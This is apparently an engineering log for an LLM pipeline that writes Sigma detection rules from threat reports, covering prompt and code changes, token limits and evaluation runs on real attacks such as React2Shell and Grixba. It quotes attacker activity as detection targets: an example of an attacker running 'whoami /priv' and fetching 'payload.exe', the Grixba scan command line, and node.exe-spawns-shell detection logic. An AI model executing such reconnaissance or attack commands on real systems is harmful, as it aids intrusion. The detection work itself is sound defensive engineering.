- **In a run** (`rule_health`, and the new records): a: "do not use" hits outside a detection must be 0 by
  construction; cases regenerated, and of those, for which reason; b: patterns with a backslash that the check finds;
  c: attack-vector answers that failed to parse, and of those salvaged, with the fields kept.
- **No harm (gate):** S1r, S3u and S5u as the user gets them, paired, bootstrap 95% CI (`compare_arms`).
- **Keep the change if** the mechanisms hold (a: 0 hits outside a detection; fewer cases regenerated for a "do not
  use" hit) and no gated score is lower with its CI entirely below 0.
- **The run:** a 2-case live check first. The two-arm comparison (A = `main`, B = `main` + Change 57, the 42
  Windows/Linux tuning cases, interleaved one case at a time) can share a session with the next change as a third
  arm, as Changes 55 and 54 did; when, is the user's call. Until then the change stays on its branch.

## 2026-11-10 — Change 57 built offline, on branch `change57-checks` (`15421cf`); its offline measure

**Built** (tests first, 18 new; the branch's suite 1,178 pass; `main` is untouched and stays the rerun's arm C):
- **a.** `coverage_gap_check` searches the "do not use" strings in the rules' detections: the names of the
  selections, their field names and their values; not the condition, title, description or references. A rule that
  is not readable YAML, or has no detection block, is searched whole.
- **b.** Candidate patterns are compared with the backslashes removed on both sides. Where a pattern may be found
  (the whole rule) is unchanged.
- **c.** An attack-vector answer that is not valid JSON keeps the complete fields before the error
  (`salvage_json` on the text up to it); `attack_vector.salvaged` lists them, the reasoning says so; the fields
  after the error take their defaults (so the confidence is 0 and the coverage retry is skipped, as for a failed
  answer today). With nothing complete, the empty vector as before.
- **d.** The PoC step takes the linked GitHub files and gists first, then the page's blocks; limits unchanged.
- **Records:** `first_pass_rules` (the first answer's final rules) and `regeneration_reason` (`validation`, or
  `coverage` with its triggers: `initial_access`, `patterns`, `do_not_use`), on both paths (`run_sync`, the web
  app's). The harness keeps them in the row (`bd3e669`, on `main`).

**Offline measure d** (`eval/poc_snippets.py`, `bd3e669`; the 42 Windows/Linux tuning cases, saved pages and saved
GitHub files, no model): 22 cases have code for the PoC step and **7 link to GitHub code that is saved. The PoC
step's prompt holds it in 3 of the 7 with `main`'s code and in 7 of the 7 with the branch's.** (The 4 it missed:
UNC2452 PowerShell Pattern, CVE-2021-44077, CVE-2024-3094, Confluence CVE-2021-26084.)

**A check of function, not a result:** the branch's check applied to arm C's saved final rules reports 0 "do not
use" hits where `main`'s reported 17 (in 14 cases), and finds 83 patterns where `main`'s found 78. What that does to
the regeneration, and to the rules, needs a run: the first answers are not in those rows.

**Next:** the 2-case live check and the two-arm run, when the Spark is free and the user says; the real-attack check
of Changes 55 and 54 is still open and goes first.

## 2026-11-10 — Real-attack check of the three arms `[DEMO]`: React2Shell caught by A and C, not by B; Grixba could not be run

One run per arm on one report: a demonstration, not a rate. Rows `eval/results/c55c54r2_check_{A-main,B-change55,C-change55-54}.jsonl`;
the rules on the recording: `eval/rules_on_recording.py`, `eval/results/c55c54r2_check_recordings.jsonl`. The expert
rule matches 1 event of the recording (record 67583; Zircolite and Hayabusa agree).

**React2Shell (`271de298`), caught as defined on 2026-11-09:**
- **A (`main` before the merge): caught.** Rule 3 (`ParentImage` ending in `\node.exe`, `Image` ending in
  `\powershell.exe` or `\cmd.exe`) matches the expert's event and nothing else. This time review did not break it.
  Its rule 2 is not readable YAML.
- **B (+ Change 55): not caught.** The check put back all 3 rules that review had broken, so all run. Its two
  process rules look for JavaScript source (`child_process.execSync`, `spawn`) in the command line of `node.exe`:
  strings from inside the code, in a field that does not hold them (the audit's D2).
- **C (+ Change 54, today's `main`): caught.** Rule 2 is the same parent-and-child rule as A's. **Not through the
  footprint:** C's attack-vector answer was not valid JSON (`Expecting value: line 17 column 18`), so the stage fell
  back to the empty vector: no footprint, no patterns, "No primary attack vector identified". The rules were written
  from the analysis alone. Change 57's part c is about this failure.
- **Reading:** the catching rule appears with and without the footprint, and is missing in the arm between them.
  For this report the difference between arms is what the rule writer happened to write, as on 2026-11-09.

**Grixba (`af688c76`): not run in any arm.** The analysis call did not end: A was tried five times (three while
another user's model was on the Spark, two on a free Spark) and C once; each ran past 10 minutes and was stopped.
On 2026-11-08 the same call returned 5,047 tokens in 113 s. Found while looking: since Change 52 the output limit is
32,768 tokens; at today's 25 to 40 tokens per second an answer that does not stop needs 14 to 22 minutes to reach
it, more than the client's time limit, so the cut (and its salvage) is never reached and the run stops on a failed
call. To decide: a limit that the time limit can reach, or a time limit above it. B was not tried on Grixba.

## 2026-11-10 — Why an answer that does not stop is never cut: the numbers (a reading of saved rows and of the client's settings)

Follow-up to the Grixba stall above. Read from the code and from four citable runs (the rerun's three arms and
`c53_tuning60`; 1,068 calls); a one-off reading, to choose a fix, not a result.

- The local client is the OpenAI client with its defaults: **600 s to read an answer, and 2 silent retries of a
  request that timed out.** The pipeline never sees the first two timeouts, so a call that does not end holds the
  Spark for up to 30 minutes with the same prompt (two calls in those runs took 737 s and 1,234 s: one had been
  retried). An identical prompt gets the identical answer (CH7 51), so the retries cannot help.
- The output limit is **32,768 tokens** (Change 52). In 600 s it is reached only above 55 tokens per second. The
  runs' median is 54, the slowest twentieth is at 33 or less, today's cases ran at 25 to 40.
- **No finished answer comes near it:** the longest in the four runs is 6,965 tokens (an analysis); none is over
  8,000. Change 52 raised the limit for the analysis's long indicator lists; Change 53 has since shortened them.
- So today a looping answer is neither cut nor salvaged (Changes 24 and 52 never act): the call times out three
  times and the run stops on a failed call, as with Grixba.

**Options, for the user:** (1) lower the limit to a value the time limit reaches at the slow speeds and that no
finished answer approaches (12,288 tokens is reached at 20.5 tokens per second and is 1.8 times the longest finished
answer; 16,384 needs 27.3); (2) stop the client's silent retries of a timeout, so a stalled call costs 10 minutes,
not 30; (3) raise the time limit instead, which lengthens every stall on a shared server. Recommended: 1 and 2.

## 2026-11-10 — Change 58 planned (the user: "do both"): an answer that does not stop is cut within the time limit, and an identical request is not sent again

**Why:** the entry above. Options 1 and 2, chosen by the user.

**The change:**
1. **Output limit 32,768 → 12,288 tokens** for every step that does not think (`OUTPUT_TOKEN_LIMIT`; the thinking
   limit is unused and stays). 12,288 is 1.8 times the longest finished answer of the four runs read (6,965) and is
   reached in 600 s at 20.5 tokens per second.
2. **The client no longer retries a request that timed out** (`max_retries=0` on the local OpenAI client). The
   pipeline sees the first timeout as the failed call it is.
3. **The same rule for a cut answer, at temperature 0** (stated here because it goes beyond the two options, and it
   follows from them): Change 24 retries a cut answer "as often as the client retries a timeout". An identical
   request at temperature 0 gets the identical answer, so the attack-vector, PoC and analysis steps (temperature 0)
   are not asked again after a cut; the analysis keeps what the cut answer finished (Change 52). Generation (0.3)
   and review (0.2) sample, so a cut answer there is still retried twice. Without this a looping analysis would be
   generated three times before it is salvaged.

**Measures, fixed now:**
- **Offline, exact:** no finished answer in the four runs read is longer than the new limit (0 of 1,068 calls over
  12,288 tokens; none over 8,000), so the change alters no call of those runs.
- **Live:** the Grixba report (`af688c76`) through the changed code: the case finishes; its analysis call is cut at
  the limit once, not retried, and its finished part is kept (`analysis_salvaged`), or it finishes by itself; no
  call lasts longer than the client's time limit.
- **Merge when** the live check holds. No two-arm run: by the offline measure the change acts only on answers that
  do not finish, and none of the 42 tuning cases has one today.

## 2026-11-10 — Change 58 built, checked live and merged (`bf64679`); Grixba on today's `main`: not caught `[DEMO]`

**Built** on branch `change58-output-limit` (`bb07311`), tests first (the suite 1,169 pass after the merge):
`OUTPUT_TOKEN_LIMIT` 12,288; the local OpenAI client with `max_retries=0`; an answer cut at temperature 0 is asked
for once, one that samples up to three times.

**A correction to the plan's offline measure:** "no finished answer over the new limit" holds for the four runs read
(longest 6,965), not for every saved run: September's baseline v2 holds one finished answer of 12,374 tokens (the
analysis of the Turla report, from before Changes 32 and 53 shortened the analysis's lists), which today's limit
would cut by 86 tokens. The test that justified the limit by baseline v2 now takes `c53_tuning60` as its reference
and says so.

**Live check** (Grixba, `af688c76`, the merged code; row `eval/results/c58_live_grixba.jsonl`, CITABLE): the case
finishes in 370 s; 7 calls, none cut, none failed, the longest 89 s. **The analysis ended by itself this time**
(3,903 tokens), five hours and a rebuilt tunnel after the calls that did not end: the same prompt, a different
answer, as CH7 51 describes. So the check holds in its second form (the case finishes, no call near the time
limit); **the cut itself was not seen live**, only in the tests. Merged as planned.

**Grixba on today's `main` `[DEMO]`** (`eval/rules_on_recording.py`, `eval/results/c58_live_grixba_recording.jsonl`;
one run): **not caught**, 9 rules, all of them put back by Change 55's check after review broke them. The expert's
event is `GRB_NET.exe -m:scan -i:f -d:list.txt` started by `cmd.exe`. Our rule 3 asks for `Image` ending in
`\GT_NET.exe` **and** `ParentImage` ending in `\explorer.exe`: it has one of the tool's two file names (the report
gives both; the recording uses the other) and a parent taken from another step of the footprint (`explorer.exe`
starts `EarthTime.exe`). Either condition alone makes it miss. On 2026-11-09 a rule naming both files and no parent
caught this event. The expert's rule names no file at all: it matches the tool's command-line options.
**With this the real-attack check of Changes 55 and 54 reads: React2Shell caught by A and C, missed by B; Grixba
missed by today's `main`** (A and B could not be run on it).

## 2026-11-10 — Change 59 planned (the user: "let's go with 1"): a rule for each step the report shows, in the log that records it; nothing else is required

**Why:** rule health on the rerun's three arms (entry above): the rule writer is required to write a rule per
tactic, a rule on the entry point whatever the logs record, and to use the candidate patterns; a third of those
patterns come from places no log records and most of them end up in a rule (27 to 38 per arm), often in a field
that cannot hold them. Changes 55 and 54 did not touch these requirements. Today's Grixba miss adds one: a rule that
took its parent process from one footprint step and its program from another.

**The change** (the rule writer's instructions and the coverage check; the attack-vector and analysis prompts, the
inputs of the rule writer, retrieval and review are unchanged):
1. **No rule per tactic.** Instruction 7 ("AT LEAST N rules — one per stage") and the block "Kill-chain coverage
   (MANDATORY)" become: no minimum number of rules; write a rule only for behaviour the evidence shows (a footprint
   step, a candidate pattern from a logged place, an indicator with its context), not for a tactic because it is
   listed. The sentence against ANDing indicators of different steps stays. The coverage check's "fewer rules than
   stages" warning goes.
2. **A rule on the entry point only when a log records it.** Instruction 2 ("MUST target the PRIMARY ATTACK VECTOR …
   MANDATORY") becomes: write that rule when a log source on SigmaHQ's tables records the entry point and the
   taxonomy has a field that holds it; otherwise write none and say so in the notes. "Initial access not covered"
   stays a note for the analyst and no longer regenerates the rules.
3. **Patterns from places no log records are context.** A pattern whose place is `file_content`, `network_payload`,
   `request_body`, `response_body` or `response_header` is shown to the rule writer as "not recorded by a log" with
   the instruction not to match it in a field of another kind. The coverage check leaves these patterns out of its
   "unused patterns" count, which still regenerates when half of the remaining patterns are unused.
4. **One step, one rule.** Instruction 2b: a rule for each footprint step whose evidence is a quote and whose log
   source is on the tables (today: at least one rule on some step); the actor and the target of a rule come from the
   same step. Each rule's heading says which step it detects and what in the report shows it.

**Measures, fixed now** (arms: A = `main`, B = A + Change 57, C = B + Change 59; the 42 Windows/Linux tuning cases,
interleaved one case at a time, one session; `summarise` CITABLE for each; Change 57 is read B against A as its plan
says, Change 59 C against B):
- **Mechanism (must move), `rule_health`:** candidate patterns from places no log records that a rule uses: fewer in
  C than in B; rules per case: lower in C (paired, bootstrap 95% CI entirely below 0, `compare_arms`).
- **No harm (gate):** S1r, S3u and S5u as the user gets them, paired, bootstrap 95% CI; and Change 54's M2 (cases
  with a parent-process rule, `footprint_measures`) not lower in C than in B at exact McNemar p < 0.05.
- **Keep the change if** both mechanisms move and no gate fails.
- **Also reported:** cases regenerated and for which reason (Change 57's record); the first rule's log source
  (cases on `webserver`); rules with a field SigmaHQ never uses with their log source; M3 of Change 54; tokens and
  time.
- **Real-attack check after the run `[DEMO]`:** React2Shell and Grixba through B and C, their rules on the
  recordings, caught as defined on 2026-11-09. Grixba's miss of today is one of this change's reasons, so for
  Grixba it is a check of function, not evidence.

**Not in this change:** the attack-vector prompt's list of places (web-shaped; the unlogged set above is read from
it as it is); what the rule writer is given (it still does not read the report); what makes a detection good
(names against behaviour, exclusions, levels); review.

## 2026-11-10 — Change 59 built offline, on branch `change59-evidence-rules` (`e6619d8`, on top of Change 57)

**Built** (tests first, 16 new; the branch's suite 1,200 pass). The branch starts from `change57-checks` brought up
to today's `main` (`3597203`), so the three arms are A = `main` (`bf64679` or later), B = `change57-checks`,
C = `change59-evidence-rules`.
- **Rule-writing prompt:** instruction 7 is "No minimum number of rules … not for a tactic because it is listed";
  instruction 2 asks for a rule on the entry point "only when a log source on SigmaHQ's tables records it", else
  none and a line in the notes; instruction 2b asks for a rule for each footprint step whose evidence is a quote,
  with "the actor and the target of a rule from the same step"; instruction 3 says a pattern "not recorded by a
  log" is context and is not matched in a field of another kind; a rule's heading says which step it detects and
  what in the report shows it; the vector's heading no longer says "anchor at least ONE rule on this". Orders in
  capitals in the prompt: 15 → 10; the template is 783 characters longer (8,098 → 8,881).
- **The tactics block** lists the tactics as "context: not a number of rules to reach" (it said MANDATORY).
- **Candidate patterns** from `file_content`, `network_payload`, `request_body`, `response_body` and
  `response_header` are shown as "not recorded by a log: context only".
- **Coverage check:** those patterns are left out of the covered and unused lists (kept apart in
  `payload_signatures_unlogged`); "fewer rules than stages" is gone (`kill_chain_gap` is always None); the
  entry-point note stays in the warnings.
- **Regeneration:** triggers are now "half of the patterns from logged places unused" and a "do not use" string in
  a detection; an uncovered entry point no longer regenerates, and the retry's instructions no longer demand that
  rule or a rule per stage.
- **Three older tests** pinned the old wording (the MANDATORY tactics block, instruction 2's "PRIMARY ATTACK
  VECTOR", the `initial_access` trigger) and now pin the new one.
- **Harness side (`main`, `454c187`):** `rule_health` reports the log sources of the first rules (arm C of the
  rerun: `process_creation` 29, `webserver` 9, `file_event` 2, `process_access` 1, `registry_set` 1).

**Nothing is measured yet:** a prompt change shows only in a run. Next, when the Spark is free: Change 57's 2-case
live check, a 2-case live check of this branch, then the three-arm session of the plan.

## 2026-11-10 — Change 60 planned (the user: "let's do the big changes"): review returns its findings and only the rules it changes

**Why:** review is asked to return every rule again, typed inside a JSON string. In arm C of the rerun (today's
`main`) it writes **131,397 answer tokens, more than any other step, in 27% of the model time; of 199 rules, 144
come back identical**, 18 with only their tags, description, level or false positives changed and 37 with their
detection or log source changed; Change 55's check put 19 back because review had broken them (a one-off reading
of the saved rows). Retyping 199 rules to change 55 is where the breakage comes from, and JSON is the format
Change 36 already left for the rule writer because of its backslashes.

**The change** (review's answer and how code uses it; what review is asked to look for stays, with two exceptions
named below):
1. The rules go to review numbered, each in a `yaml` block.
2. Review answers in text, not JSON: a list of issues (`- [error|warning|info] rule N: …`), then **only the rules it
   changes**, each complete, under `### Rule N: <what changed>` in a `yaml` block, as the rule writer answers since
   Change 36; then a short summary. A rule it does not return stays exactly as written.
3. Code puts each returned rule in its place and applies Change 55's check to it (a returned rule that does not run,
   where the written one did, is dropped). A rule number that does not exist is ignored and recorded.
4. **Two things review can no longer do**, because the answer has no place for them: change the number of rules
   ("merge or split selections" stays, inside a rule; "keep the most comprehensive of duplicate rules" goes; in the
   rerun review kept the number of rules in 42 of 42 cases) and return prose in place of a rule.
5. Issues keep their meaning: an issue marked `error` still triggers the one regeneration, as today.

**Measures, fixed now** (arm D = C + Change 60, in the same session as the plan of Change 59: A `main`, B + 57,
C + 59, D + 60; read D against C):
- **Mechanism (must move):** review's answer tokens per case: lower in D (paired, bootstrap 95% CI entirely below
  0); rules put back by Change 55's check: fewer in D.
- **No harm (gate):** S1r, S3u and S5u as the user gets them, paired, bootstrap 95% CI.
- **Keep the change if** both mechanisms move and no gated score is lower with its CI entirely below 0.
- **Also reported:** rules review returned against rules reviewed; rules whose detection changed; seconds per case;
  issues by severity; cases regenerated for validation errors; rule health.

**Not in this change:** what review looks for (its checklist, the field hint that is wrong for Sigma's
`process_creation`, "IoC enrichment"); whether review should see the report or the log source's fields; fixing
tags in code.

## 2026-11-10 — Change 60 built offline, on branch `change60-review-edits` (`a43841c`, on top of Change 59)

**Built** (tests first, 14 new; the branch's suite 1,214 pass). Arms of the planned session: A `main`, B
`change57-checks`, C `change59-evidence-rules`, D `change60-review-edits`, each on top of the one before.
- **Review's prompt:** the output format is three parts of text: `### Issues` (one `- [error|warning|info] rule N:
  …` per line, or `- none`), then only the rules it changes, each complete under `### Rule N: <what changed>` in a
  `yaml` block, then `### Summary`. It is told that a rule it does not return is kept exactly as written, that a
  backslash is written once, and that a condition is copied character for character unless the condition is what
  it corrects. "Deduplication" is gone and the number of rules is kept; the rest of its checklist is unchanged.
- **Review's input:** the rules are numbered, each in a `yaml` block.
- **Code** (`parse_review`): reads the issues (an unknown severity or a line without one counts as a warning), the
  returned rules by number and the summary; a number that does not exist is ignored and recorded; an answer in
  another shape, or a failed call, changes nothing. Returned rules take their place and go through Change 55's
  check; the others are the written rules, byte for byte.
- **Record:** `review_returned` (the rules returned, numbers ignored, whether the answer had the expected form);
  the harness keeps it in the row (`main`).
- **One older test** of the stage fed a JSON answer and now feeds the new form.

**Nothing is measured yet.** Whether the model keeps to the new form, how many rules it returns, and what that does
to the rules needs the live check and the session.

## 2026-11-10 — Change 61 planned (the user: "code in place"): the page reader reads the page in its order, each text once

**Why** (the audit's D8): `_extract_page_content` moves every code block to the top of the page's text ("Code/Config
Snippets") and the prose after it, so a command is no longer next to the sentence that says who runs it. That order
was set when the stages read only the first 8,000 or 4,000 characters, so that code survived the window; they read
100,000 since Change 12. Also, prose is taken from every `p`, `li`, `td`, `blockquote`… in turn, so a paragraph
inside a list item is read twice. The page reader has no test.

**A probe of a prototype on the saved pages** (one-off, not cited; the tool built with the change redoes it):
reading each text once makes the uncut text **20% shorter over the corpus's 378 pages** (10.55 M → 8.40 M
characters; one discussion page 627 k → 165 k) and **10.5% shorter on the 44 pages of the 42 tuning cases**; pages
over the 40,000-character cut: 34 → 21 (tuning 3 → 1). Cutting the in-order text at 40,000 would lose code that the
code-first order keeps (one tuning page, 23 blocks); with the rule in 2 below, **every block the old reader keeps is
kept on the tuning pages (181 of 181)**, and on 4 of the 378 pages fewer (18 blocks). 1,370 of 1,557 blocks have a
piece of prose right before them. **One corpus case would fall under the 2,000-character threshold** (`6d5b8176`,
a SigmaHQ pull-request page, never run), which would change the seed-0 sample: see 4.

**The change** (`stage_preprocess` only):
1. **In order, each text once.** Code blocks (`<pre>` of 20+ characters; a multi-line `<code>` of 50+, as now) stay
   where they are in the page, fenced as now. Prose comes from the same elements as now, in page order, but an
   element inside one already read is not read again; a code block inside a text element splits it, in place.
2. **Code past the cut is kept.** When the page is longer than the 40,000 characters a page may give, the code
   blocks that would fall after the cut are kept at the end under a heading saying so ("Code further down the
   page…"), and the in-order part is shortened to make room for them (to no less than half the budget).
3. Unchanged: the elements removed (navigation, footer…), the 40,000-character budget per page, the 3 pages, the
   title, the language guess, the fences the PoC stage reads.
4. **The case sets do not move on merge.** The harness selects the corpus with `main`'s reader (the 2,000-character
   threshold), and the seed-0 sample draws from it; one case crossing the threshold would change the sample. Before
   this change is merged, `load_cases` takes the corpus as selected today (a committed list of its case ids), so no
   set changes. During the session nothing moves: the harness keeps today's reader until the merge.

**Measures, fixed now:**
- **Offline, exact (no model), a committed tool on the saved pages, old reader against new:** characters per page;
  pages at the cut; code blocks kept (must be: no page of the 42 tuning cases keeps fewer); blocks with prose right
  before them; the case sets of every manifest under the frozen selection (must be unchanged).
- **In the session (arm E = D + Change 61, read E against D):** no harm on S1r, S3u and S5u, paired, bootstrap 95%
  CI; prompt tokens of the attack-vector and analysis calls per case (reported; expected lower where pages repeat
  text); PoC snippets per case; rule health.
- **Keep the change if** the offline conditions hold and no gated score is lower with its CI entirely below 0. Its
  purpose (code read next to its explanation) has no direct measure; that is said with the result.
- **Not in this change:** table rows as one line, prose in plain `div`s, image text (Change 56's draft plan places
  it in the code pile; with this change it would go in place, and that draft says so).

## 2026-11-10 — Change 61, addition before it is built: the reader joins words at every inline tag

Found while writing the reader's first tests, before any code changed. The reader takes an element's text with
`get_text(strip=True)`, which strips every piece of text and joins the pieces with nothing. So the spaces around a
link, a bold word or inline code disappear: `<p>The attacker ran <code>whoami /priv</code> and then <a>downloaded</a>
<b>payload.exe</b> to <i>C:\Temp</i>.</p>` is read as **"The attacker ranwhoami /privand thendownloadedpayload.exe
toC:\Temp."** On the pages of the 42 tuning cases, 4,000 of 12,230 `p` and `li` elements lose a space this way (a
one-off count; menus included). Every stage reads this text, and a command written inline in a sentence reaches the
model glued to its neighbours.

**Added to the change (5):** a text keeps the spaces the page has: its pieces are joined as written, then runs of
whitespace become one space. Where the page has no space between two parts (`<b>Ex</b>ample`) none is added.
**Added to the offline measures:** elements whose text gains a space. The rest of the plan is unchanged. This makes
the change two fixes of one function: what the attribution can separate is only what the offline measures show.

## 2026-11-10 — Change 61 built offline, on branch `change61-code-in-place` (`baa4c8d`, on top of Change 60); its offline measure

**Built** (tests first, 16 new: the page reader had none; the branch's suite 1,230 pass). `_extract_page_content`:
code blocks are replaced by markers where they are, the page is walked in order (iteratively, since broken pages
nest deeper than Python's recursion), each element prose is read from gives its text once with the page's own
spaces (runs of whitespace as one), a block inside such an element splits it in place, and `_assemble` joins the
pieces; past the 40,000-character budget the blocks that would be cut follow `CODE_FURTHER_DOWN` at the end, the
in-order part shortened to make room (to no less than half the budget, never inside a block).

**Offline measure** (`eval/page_reader_effect.py`, `main`'s reader against the branch's, on the saved pages; exact,
no model):

| | the corpus (341 cases, 378 pages) | the 42 tuning cases (57 pages) |
|---|---|---|
| characters given to the stages, old → new | 4,957,329 → 4,410,735 | 902,847 → 825,294 |
| the same without the budget | 10,554,038 → 8,445,202 | 952,076 → 858,704 |
| pages over the 40,000-character budget | 34 → 21 | 4 → 2 |
| the old reader's code blocks kept by the new | 1,351 of 1,369 (4 pages keep fewer) | **253 of 253** |
| the new reader's blocks after a line of prose | 1,039 of 1,351 | 195 of 253 |
| `p`/`li` elements that lose a space with the old reader | 13,525 of 65,348 | 2,146 of 12,230 |
| cases crossing the 2,000-character threshold | **1** (`6d5b8176`) | 0 |

(The addition's 4,000 of 12,230 came from a looser one-off count; the tool's definition is stricter: the stripped
text equals the spaced one but for spaces, and has fewer of them.)

**Against the plan's conditions:** no page of the 42 tuning cases keeps fewer code blocks (holds). The case sets:
one corpus case crosses the threshold, so the freeze of the corpus (plan, point 4) is needed before any merge;
until then the harness keeps `main`'s reader and nothing moves. The 4 corpus pages that keep fewer blocks (18 blocks)
are long pages whose code alone is more than half the budget.

**Next:** Change 61 is arm E of the session (A `main`, B + 57, C + 59, D + 60, E + 61), about 12 to 13 hours on a
free Spark, which the user may split into two nights; and the live checks first.

## 2026-11-10 — The run plans of Changes 57, 59, 60 and 61 revised (the user: "let's start going towards one"): one two-arm session, `main` against the four together

**Why:** measured one at a time, the four changes needed five arms in one session (about 12 to 13 hours on a free
Spark, two nights). The user wants to move towards one version.

**The session, replacing the arms planned in the four entries above:**
- **A = `main`** (with Changes 55, 54 and 58), **B = `change61-code-in-place`**, which holds Changes 57, 59, 60 and
  61 on top of `main`. The 42 Windows/Linux tuning cases, interleaved one case at a time, one request at a time;
  about 5 hours. `summarise` CITABLE for both.
- **A 2-case live check of B first** (the four together), instead of one per branch.

**What is read, B against A:**
- **Each change's mechanism, from B's own records**, as in the shared run of Changes 30 to 33:
  - Change 57: "do not use" hits outside a detection 0 (`rule_health`); the regeneration's reasons; patterns
    holding a backslash that the check finds; attack-vector answers salvaged. Its PoC part is shown offline (7 of 7).
  - Change 59: patterns from places no log records used by a rule, fewer; rules per case, lower (paired CI).
  - Change 60: review's answer tokens per case, lower (paired CI); rules put back by Change 55's check, fewer.
  - Change 61: its offline conditions hold (entry above); attack-vector and analysis prompt tokens per case, reported.
- **The gate, on the four together:** no gated score (S1r, S3u, S5u, as the user gets them) lower with its 95% CI
  entirely below 0; cases with a parent-process rule (Change 54's M2) not lower at exact McNemar p < 0.05.

**Decision rule:**
- **If the gate holds,** the four are merged into `main` together (Change 61 after the corpus is frozen). A change
  whose mechanism did not move is named in the result, and the user decides whether it stays.
- **If the gate fails,** the session's records show where (rule health, the regeneration's reasons, review's
  returns, the reverts), and the changes are separated by a run of their own before any merge.
- **Disclosed with the result:** the four changes' effects on the scores cannot be separated, only their mechanisms
  (as CH7 42 says of the shared run). The separate arms planned above are not run.

**After the run `[DEMO]`:** React2Shell and Grixba through B, their rules on the recordings, as on 2026-11-10.

## 2026-11-10 — The corpus frozen (Change 61, point 4), on `main`

`load_cases` now keeps, at the 2,000-character threshold, the verdicts of `eval/corpus_frozen.json`: 341 cases
judged, 303 selected, with the page reader of `main` today (`eval/freeze_corpus.py`). A case the freeze never saw
is judged by its length, as before; another threshold ignores the freeze. Tests first (7; the one that reads the
saved pages is skipped where they are absent).

**Checked with Change 61's reader** (a one-off check, the reader loaded from its branch): every manifest gives the
same cases in the same order (303, 60, 60, 60, 59), and the seed-0 sample's 42 Windows/Linux tuning cases are
identical. **Without the freeze, 16 of the 42 would change:** the one case that falls under the threshold shifts the
stratified sample. So no comparison with an earlier run would have been paired on the same cases after the merge;
with the freeze, all of them still are. Nothing changes for any run so far: today's reader gives the frozen verdicts.

## 2026-11-10 (late evening) — Live check of the combined version (Changes 57, 59, 60, 61): CITABLE; two of its mechanisms did not show

**Run:** the first 2 of the 42 tuning cases (CVE-2024-35250, Defrag Deactivation) through `change61-code-in-place`
(`bf51b66`), 23:36 to 23:41 EST, the Spark free. Row `eval/results/c61_livecheck.jsonl`; `summarise` CITABLE (every
gate passes; no failed or refused call; nothing cut). Compared descriptively with the same two cases in the rerun's
arm C (today's `main`'s pipeline).

**What worked as built:**
- The records are written: `regeneration_reason`, `first_pass_rules` (none: no case was regenerated), review's
  answer read in the new form (`readable` in both), `payload_signatures_unlogged`, 0 "do not use" hits.
- The CVE case, regenerated by `main` (2 generation and 2 review calls), was not regenerated: its uncovered entry
  point is now a note. 128 s against 162 s.
- The Defrag case's attack-vector and analysis prompts are 22% smaller (10,055 → 7,847 and 10,414 → 7,630 tokens):
  its page repeated text that the new reader reads once.
- All 7 rules run; nothing was reverted.

**What did not show** (two cases, so anecdotes; the session measures it):
- **Review returned every rule** (4 of 4, 3 of 3), changing in each mostly the tags or a modifier (`|endswith` →
  `|contains`), so its answer is not shorter (1,708 and 1,337 tokens; `main` 1,586 to 1,829 per call). Change 60's
  first mechanism may not move unless review stops editing tags; its second (fewer reverts) cannot show in two cases.
- **The rule writer still used patterns marked "not recorded by a log"**: in the CVE case the attack-vector step put
  its six patterns (IOCTL and function names) under `network_payload`; the first rule matches four of them in
  `CommandLine`, which instruction 3 now asks it not to do. 4 of the 8 such patterns of the two cases were used.

**Decision:** the user's. The session as planned measures both mechanisms on 42 cases; or a change to the wording
first (review not editing tags that code already checks; the patterns kept out of the rule writer's list instead of
labelled), which would need its own short check.

## 2026-11-11 (just after midnight, EST) — Changes 60 and 59 adjusted after the live check, before the session (the user: "adjust the wording first")

Written before any code changes, as the clarification of Change 54 was. Both adjustments target what the live check
showed on 2 of the 42 tuning cases, so they are tuned on those two (disclosed with the result). Made on the
combined branch (`change61-code-in-place`), which is arm B; the separate branches are no longer run.

**Change 60 (review):** review returned every rule, mostly to rewrite tags or swap a modifier. Its "Optimization"
part asked it to apply improvements "where beneficial". Now: **return a rule only to fix a problem listed under
Issues**: a field the log source does not have, detection logic that cannot catch the attack, a condition that does
not resolve, a string that cannot appear in the log, a rule that would fire on ordinary activity, or a tactic
mismatch the code-computed check above lists. A rule returned for such a problem may also get, in it, merged or split
selections, false-positive entries and better modifiers. **No rule is returned only to rewrite its tags, title,
description, references, false positives, level or modifiers.** "IoC enrichment" (adding IPs and hashes as optional
filters) goes: it contradicts the analysis prompt, which says such values rarely make a rule. The severities keep
their meaning (an `error` still triggers the one regeneration).

**Change 59 (rule writer):** a pattern labelled "not recorded by a log" was still matched in `CommandLine`. Now such
patterns are **left out of the rule writer's list of candidate patterns** (a line says how many were left out and
why); instruction 3 keeps a general sentence: a string from inside a script, a file or a request body is not in the
command line or the URL. The coverage check already leaves them out.

**Measures and decision rule: unchanged.** A 2-case live check on the same two cases first; then the session.

## 2026-11-11 — Second live check, after the adjustment (`ad81dad`): review returns only rules with a listed problem; patterns from unlogged places used less, not never

The same 2 cases, 00:01 to 00:05 EST, the Spark free; `eval/results/c61_livecheck2.jsonl`, CITABLE. Arm B of the
session now points at `ad81dad`.
- **Review:** CVE-2024-35250, **2 of 3 rules returned** (first check 4 of 4), its answer 1,118 tokens (first
  check 1,708; `main` 1,586 and 1,690 in two calls): one log-source correction, one detection change. Defrag
  Deactivation: 3 of 3 returned, **each for a tactic mismatch the code-computed check listed** (the reason the
  adjustment keeps), 1,462 tokens. No rule returned only for tags, wording or modifiers.
- **Patterns from places no log records:** left out of the list, they were still used in 2 of 8 (first check 4 of
  8): the CVE case's third rule matches two IOCTL names in `CommandLine`, taken from the indicators or the summary,
  which still hold them. The first rule is now an `image_load` rule on the driver.
- No regeneration, nothing reverted, all 6 rules run.
- **Seen in passing:** Defrag's third rule names a `.sys` file as the writing `Image` (the module-as-program
  pattern Change 54's clarification counts).

Two cases, both used to make the adjustment: a check of function. The session measures it.

## 2026-11-11 — The fixed list of "places no log records" (Change 59) checked against SigmaHQ's data: wrong for its largest member; arm B not run as it is

**Asked by the user:** is anything hardcoded? Yes: Change 59 holds a fixed list of five of the attack-vector step's
place labels (`file_content`, `network_payload`, `request_body`, `response_body`, `response_header`) that code
treats as places no log records; since the adjustment above, code removes such patterns from the rule writer's
list. The list was a measurement definition of the audit (2026-11-09), moved into the pipeline by Change 59; it was
chosen by judgement, not derived from SigmaHQ's rules. The user's view: a code check is valid when it comes from the
data of the actual rules, as a baseline against the model's errors.

**Checked against SigmaHQ's data** (fields of the six rule folders, `eval/rule_health.load_reference`; one-off):
- No Windows or Linux log source has a field for an HTTP request or response body, a response header or a network
  payload (`zeek/http` has `request_body_len`, a length; `webserver` has `cs-content-type`). For those four the list
  agrees with the data.
- **`file_content` does not:** PowerShell script-block logging records a script's text (`ps_script`
